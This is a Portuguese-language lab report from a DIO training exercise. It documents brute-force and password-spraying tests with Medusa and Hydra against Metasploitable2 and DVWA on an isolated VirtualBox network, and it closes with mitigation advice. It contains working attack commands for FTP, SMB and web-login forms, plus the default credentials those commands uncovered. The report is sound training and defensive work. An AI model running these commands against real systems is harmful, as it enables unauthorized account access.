# Relatório Técnico de Testes de Força Bruta em Ambiente Controlado (Medusa e Hydra)

Dec 15, 2026

## Resumo Executivo

Este relatório documenta os testes de força bruta realizados em ambiente controlado, conforme desafio prático de cibersegurança proposto pela DIO, incluindo falhas identificadas, correções aplicadas e recomendações de mitigação.

| Item | Detalhe |
| --- | --- |
| Atacante | Kali Linux (VirtualBox) |
| Alvo | Metasploitable2 com DVWA |
| Rede | VirtualBox Host-only (isolada) |
| Ferramentas | Medusa, Hydra |
| Serviços testados | FTP, formulário web (DVWA), SMB |

Status: os três testes (FTP, formulário web e SMB) foram executados e validados com sucesso.

## Escopo e Ambiente de Teste

As duas VMs (Kali e Metasploitable2) foram configuradas no VirtualBox com adaptador de rede **Host-only**, isolando o ambiente de ataque da rede externa.

### Problemas encontrados e correções

| Problema | Causa | Correção |
| --- | --- | --- |
| VMs não se comunicavam, IP na faixa 10.0.x.x | Adaptadores de rede configurados como NAT em vez de Host-only | Configurações → Rede → Adaptador 1 → Host-only Adapter, apontando para a rede host-only já criada no VirtualBox |
| `sudo apt install` falhava com erro de DNS ("Falha temporária resolvendo http.kali.org") | Rede Host-only não tem acesso à internet | Alternado temporariamente o Adaptador 1 para NAT durante instalações, retornando a Host-only depois |
| Colagem de comandos (Ctrl+Shift+V) cortava o texto ou colava conteúdo antigo | VirtualBox Guest Additions não instalado / Shared Clipboard desativado | Instalado `virtualbox-guest-utils` e `virtualbox-guest-x11`, reiniciada a VM, e ativado Dispositivos → Área de Transferência Compartilhada → Bidirecional |
| Configurações de rede não abriam/travavam | VM estava em "estado salvo", não desligada | Desligar completamente a VM (não usar "salvar estado") antes de alterar configurações |

Observação: a rede host-only isolada é necessária para o laboratório, porém remove o acesso à internet da VM, exigindo alternância temporária entre NAT e Host-only durante instalações.

## Metodologia

Para cada serviço avaliado, foi aplicado o mesmo processo: (1) reconhecimento do alvo, com verificação de conectividade e mapeamento de portas e serviços; (2) elaboração de wordlists de usuários e senhas; (3) execução do ataque de força bruta com a ferramenta apropriada; e (4) validação manual da credencial encontrada antes de registrá-la como resultado válido.

## Teste 1: Força Bruta via FTP (Medusa)

Resultado: credencial válida identificada com o Medusa (usuário `msfadmin`, senha `msfadmin`).

### Reconhecimento

```
ping -c 3 192.168.56.101
nmap -sV -p 21,80,445,139 192.168.56.101
```

Portas identificadas: 21/ftp (vsFTPd 2.3.4), 80/http (Apache), 139/445 (Samba smbd).

### Wordlists

```
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassworld\nqwerty\nmsfadmin" > pass.txt
```

### Comando

```
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

### Resultado

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

### Validação manual

```
ftp 192.168.56.101
Name: msfadmin
Password: ********
230 Login successful.
```

Login confirmado manualmente via cliente FTP, validando o resultado do Medusa.

## Teste 2: Força Bruta em Formulário Web (DVWA)

Resultado final: credencial válida identificada com o Hydra (usuário `admin`, senha `password`).

### Tentativa 1: Medusa, módulo `http` (sem sucesso)

```
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http -m PAGE:'/dvwa/login.php' -m FORM:'username=^USER^&password=^PASS^&Login=Login' -m 'FAIL=Login failed' -t 6
```

O módulo `http` não reconhece os parâmetros `PAGE`, `FORM` e `FAIL` (confirmado com `-v 6`, que exibiu `WARNING: Invalid method` para os três). Sem nenhum critério de validação configurado, o Medusa marcou **todas** as combinações testadas como sucesso (falso positivo generalizado) — inclusive usuários e senhas claramente incorretos.

### Tentativa 2: Medusa, módulo `web-form` (sem sucesso)

Sintaxe corrigida com base em `medusa -M web-form -q`:

```
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M web-form -m FORM:"/dvwa/login.php" -m DENY-SIGNAL:"Login failed" -m FORM-DATA:"post?username=&password=&Login=Login" -t 6 -v 6
```

Todas as 16 tentativas (4 usuários × 4 senhas) retornaram `ERROR ... error code 302`, sem nenhuma ser avaliada como sucesso ou falha real. Diagnóstico: o `login.php` do DVWA responde com redirecionamento HTTP (302), e esse módulo do Medusa não trata esse tipo de resposta — tornando a ferramenta inadequada para esse alvo específico.

### Tentativa 3: Hydra, módulo `http-post-form` (sucesso)

```
hydra -L users.txt -P pass.txt 192.168.56.101 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```

Resultado:

```
[80][http-post-form] host: 192.168.56.101   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
```

16 tentativas (4 usuários × 4 senhas), credencial `admin:password` confirmada.

## Teste 3: Força Bruta via SMB (Enumeração e Password Spraying)

Resultado: credencial válida identificada com o Medusa (usuário `msfadmin`, senha `msfadmin`), com acesso administrativo ao compartilhamento ADMIN$.

### Enumeração de usuários

```
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

*Observação: a saída contém caracteres binários/controle, dificultando leitura direta com `less`; os usuários usados no spray abaixo foram definidos com base no padrão conhecido do Metasploitable2.*

### Wordlists

```
echo -e "user\nmsfadmin\nservice" > sab_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

### Comando (password spraying)

```
medusa -h 192.168.56.101 -U sab_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

### Resultado

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

### Validação manual

```
smbclient -L //192.168.56.101 -U msfadmin
```

Listagem de compartilhamentos (`print$`, `tmp`, `opt`, `IPC$`, `ADMIN$`, `msfadmin`) confirmada com a credencial encontrada.

## Recomendações de mitigação

| Serviço | Recomendação |
| --- | --- |
| Formulário web (login) | Bloqueio/limite de tentativas por IP (rate limiting), CAPTCHA após N tentativas falhas, autenticação multifator (MFA), política de senha forte |
| FTP | Desativar contas padrão, usar SFTP/FTPS com autenticação forte, bloqueio de IP após tentativas falhas, desativar login anônimo |
| SMB | Desativar enumeração anônima de usuários, política de bloqueio de conta após tentativas falhas, segmentação de rede, desativar SMBv1 |
| Geral | Monitoramento e alertas de tentativas de login repetidas (SIEM/IDS), senhas únicas por serviço, MFA sempre que possível |

## Conclusão e Lições Técnicas

- **Validar sempre o critério de falha/sucesso da ferramenta antes de confiar no resultado.** Um parâmetro inválido ou mal suportado pelo módulo pode gerar falsos positivos em massa, não apenas em casos isolados — como ocorreu com `-M http` no Medusa.
- **Nem toda ferramenta funciona com todo alvo.** O módulo `web-form` do Medusa não tratou o redirecionamento HTTP (302) do DVWA; o Hydra, com `http-post-form`, lidou bem com isso. Testar ferramentas alternativas é parte legítima do processo, não um fracasso.
- **Erros de digitação em wordlists de teste acontecem** (ex.: `passworld` em vez de `password`) — conferir o conteúdo exato dos arquivos antes de interpretar um resultado.
- **Confirmar manualmente** (ex.: login real no navegador) qualquer credencial que a ferramenta reportar como válida, antes de documentá-la como prova de sucesso.
- Problemas de ambiente (rede VirtualBox, clipboard host↔VM) consumiram boa parte do tempo, vale reservar tempo extra para esse tipo de configuração em laboratórios futuros.
